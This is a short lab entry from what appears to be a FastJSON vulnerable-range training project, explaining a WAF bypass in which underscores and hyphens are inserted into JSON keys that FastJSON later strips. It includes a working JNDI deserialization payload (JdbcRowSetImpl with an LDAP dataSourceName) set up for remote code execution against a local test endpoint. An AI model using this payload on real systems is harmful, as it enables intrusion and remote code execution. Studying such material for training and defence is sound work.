---
id: waf-underscore
title: _ and - Bypass
category: WAF Bypass Techniques
navLabel: _ and - Bypass
navOrder: 27
learnOrder: 51
difficulty: Beginner
affected: Original scenario
scenario: waf-underscore
businessEndpoint: /api/parse
businessField: prefs
summary: When parsing JSON keys, FastJSON automatically replaces _ and - with an empty string. Version 1.2.36+ supports mixing _ and -.
source: 1.0.0
versions: all
---

# _ and - Bypass

## Overview
When parsing JSON keys, FastJSON automatically replaces _ and - with an empty string. Version 1.2.36+ supports mixing _ and -.

## Scenario information
- Applicable: 1.2.36+
- Method: character replacement

## Reproduction steps
1. Read the principle and scenario information above;
2. Send the payload below in the business scenario on the right or in Expert Mode (/api/parse);
3. Observe the verification panel (business response / artifacts / beacon / command output).

## Payload (Original scenario)
```json
{
  "@type":"com.sun.rowset.JdbcRowSetImpl",
  "d_a_t_a_S_o_u_r_c_e_N_a_m_e":"ldap://127.0.0.1:1389/Exploit",
  "a-u-t-o-C-o-m-m-i-t":true
}
```

## Notes
This entry was fully imported from the 1.0.0 original project scenario "_ and - Bypass" to keep the knowledge entry complete; detailed chain-level tracking may be expanded in later versions.

## Source
- FastJSON Range 1.0.0 scenario: `waf-underscore`
- Default endpoint: `/api/parse`
